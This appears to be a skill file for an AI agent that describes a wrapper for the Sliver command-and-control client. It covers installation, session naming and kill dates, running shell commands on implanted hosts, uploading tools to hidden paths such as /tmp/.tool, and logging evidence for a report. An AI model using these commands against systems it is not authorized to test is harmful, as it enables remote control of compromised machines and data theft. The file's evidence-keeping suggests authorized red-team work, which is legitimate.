---
name: c2-sliver
description: Invoke when a Sliver server already holds the session and you need to task it from this box.
---

# Sliver client

Use Sliver when the implant is already running under a Sliver server and the job
is session work: one host, interactive commands, file transfer, a quick pivot
that a beacon cannot do. For payload choice, migration and multi-operator
bookkeeping reach for `c2-mythic` instead; for plain reachability with no
framework, `pivot-c2` is cheaper.

Client lives at `deploy/c2/sliver.sh`; it never starts a server.

## Setup

```
bash deploy/c2/install.sh                  # once; prints deploy/c2/bin/sliver-client
export SLIVER_CONFIG=~/.sliver-client/configs/vps.cfg
deploy/c2/sliver.sh connect                 # exit 0 = config and server are live
```

Config comes from `sliver-server multiplayer`. One config per directory is a
framework limit; the wrapper stages the named file so no prompt appears.

## Sessions

- Name is `<host>-<yyyymmdd>`, allocated on first sight and kept under `$C2_HOME`.
  Address a session by that name, an ID prefix, or the server-side name.
- `use <name>` pins the current target; `exec`/`upload` may then omit it.
- Kill date is the name's date plus `C2_TTL_DAYS` (default 7). `sessions` lists
  the date and warns when it is past; `sliver.sh kill <name>` kills and forgets.

```
deploy/c2/sliver.sh sessions
deploy/c2/sliver.sh use web01-20261101
deploy/c2/sliver.sh exec -- /bin/sh -c 'id; uname -a'
deploy/c2/sliver.sh upload web01-20261101 ./tool /tmp/.tool
deploy/c2/sliver.sh kill web01-20261101
```

`exec` output is the agent's clean stdout/stderr; the wrapper strips its own
"Execute:" and "Active session" noise. Non-zero exit means the RPC or the target
failed — read stderr, not the exit code alone.

## Evidence

- Record session name, server-side session name and ID prefix in the fact.
- `upload`/`exec` that change state: note local path, remote path, and what
  wrote it. Hashes of anything delivered: `sha256sum` before upload.
- Screenshots and loot follow `loot-exfil`; the session is only the transport.
- A dead session in the table (`[DEAD]`) still names the host — pull the mapping
  into the report before `kill` and before the registry is cleaned.

## Failure shapes

| Symptom | Cause |
|---|---|
| `Connection to server failed` | wrong config, server down, or mTLS port blocked |
| `No config files found` | `SLIVER_CONFIG` unset or unreadable — the wrapper catches this |
| prompt hangs | more than one `.cfg` in the directory being read |

Sliver prints no exit status of its own; the wrapper derives one from the
`[-]` markers, so never trust a bare `sliver-client` invocation in a script.
